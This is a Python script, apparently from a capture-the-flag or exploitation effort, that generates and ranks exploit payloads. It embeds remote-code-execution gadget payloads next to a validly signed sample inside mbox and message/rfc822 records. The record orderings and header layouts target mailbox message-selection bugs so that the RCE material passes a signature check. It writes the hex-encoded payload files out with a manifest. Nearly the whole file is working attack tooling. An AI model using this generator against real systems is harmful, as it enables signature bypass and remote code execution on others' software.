#!/usr/bin/env python3
"""Build a compact queue for mbox/message-rfc822 inner parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-mbox-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def message(subject: bytes, headers: list[tuple[bytes, bytes]], body: bytes) -> bytes:
    out = [
        b"From cucumber@example.invalid Thu Jan  1 00:00:00 1970\n",
        b"Subject: " + subject + b"\n",
        b"Content-Type: text/plain\n",
    ]
    for key, value in headers:
        out.append(key + b": " + value + b"\n")
    out.append(b"\n")
    out.append(body + b"\n\n")
    return b"".join(out)


def rfc822(headers: list[tuple[bytes, bytes]], body: bytes) -> bytes:
    out = [b"Content-Type: message/rfc822\n"]
    for key, value in headers:
        out.append(key + b": " + value + b"\n")
    out.append(b"\n")
    out.append(body + b"\n")
    return b"".join(out)


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    shape = str(rec.get("mail_shape", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "last_message" in pattern:
        value += 70
    if "rce_then_valid" in pattern or "active_current" in pattern or "first_message" in pattern:
        value += 35
    if "full_inner" in pattern or "duplicate" in pattern:
        value += 25
    if shape == "mbox":
        value += 10
    value -= int(rec.get("body_len", 0)) // 700
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"mail_shape:{rec.get('mail_shape')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", b"X-Save", b"X-Digest"),
        ("payload_sig", b"X-Payload", b"X-Sig"),
        ("data_hash", b"X-Data", b"X-Hash"),
    ]
    rows: list[tuple[str, str, str, bytes]] = []
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest

    for fieldset, payload_key, digest_key in fieldsets:
        valid_headers = [(payload_key, valid_b64), (digest_key, valid_digest)]
        rce_headers = [(payload_key, rce_b64), (digest_key, valid_digest)]
        rows.extend(
            [
                ("mbox_header_valid_then_rce", fieldset, "mbox", message(b"current", valid_headers, b"current") + message(b"next", rce_headers, b"next")),
                ("mbox_header_rce_then_valid", fieldset, "mbox", message(b"next", rce_headers, b"next") + message(b"current", valid_headers, b"current")),
                ("mbox_active_next", fieldset, "mbox", message(b"current", valid_headers + [(b"X-Name", b"current")], b"current") + message(b"next", rce_headers + [(b"X-Name", b"next"), (b"X-Active", b"1")], b"next")),
                ("mbox_active_current", fieldset, "mbox", message(b"next", rce_headers + [(b"X-Name", b"next")], b"next") + message(b"current", valid_headers + [(b"X-Name", b"current"), (b"X-Active", b"1")], b"current")),
                ("rfc822_header_valid_then_rce", fieldset, "message_rfc822", rfc822(valid_headers, b"current\n") + rfc822(rce_headers, b"next\n")),
                ("rfc822_header_rce_then_valid", fieldset, "message_rfc822", rfc822(rce_headers, b"next\n") + rfc822(valid_headers, b"current\n")),
                ("mbox_body_last_message", fieldset, "body", message(b"current", [], valid_b64 + b"\n" + valid_digest) + message(b"next", [], rce_b64 + b"\n" + valid_digest)),
                ("mbox_body_first_message", fieldset, "body", message(b"next", [], rce_b64 + b"\n" + valid_digest) + message(b"current", [], valid_b64 + b"\n" + valid_digest)),
            ]
        )

    rows.extend(
        [
            ("mbox_full_inner_duplicate_valid_then_rce", "inner", "mbox", message(b"current", [(b"X-Inner", valid_inner)], valid_inner) + message(b"next", [(b"X-Inner", rce_inner)], rce_inner)),
            ("mbox_full_inner_duplicate_rce_then_valid", "inner", "mbox", message(b"next", [(b"X-Inner", rce_inner)], rce_inner) + message(b"current", [(b"X-Inner", valid_inner)], valid_inner)),
            ("mbox_full_inner_active_next", "inner", "mbox", message(b"current", [(b"X-Inner", valid_inner), (b"X-Name", b"current")], valid_inner) + message(b"next", [(b"X-Inner", rce_inner), (b"X-Name", b"next"), (b"X-Active", b"1")], rce_inner)),
            ("rfc822_full_inner_valid_then_rce", "inner", "message_rfc822", rfc822([(b"X-Inner", valid_inner)], valid_inner) + rfc822([(b"X-Inner", rce_inner)], rce_inner)),
        ]
    )
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, mail_shape, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_mbox_{pattern_name}_{fieldset}_{mail_shape}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_mbox",
                    "rce_variant": variant_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "mail_shape": mail_shape,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in mbox/message-rfc822 records to target mailbox message selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["selected_file"] = str(dst.relative_to(HERE))
        rec["inner_mbox_rank"] = idx
        rec["inner_mbox_score"] = score(rec)
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "mail_shapes": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key_name in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("mail_shapes", str(rec.get("mail_shape"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key_name] = counts[bucket].get(key_name, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
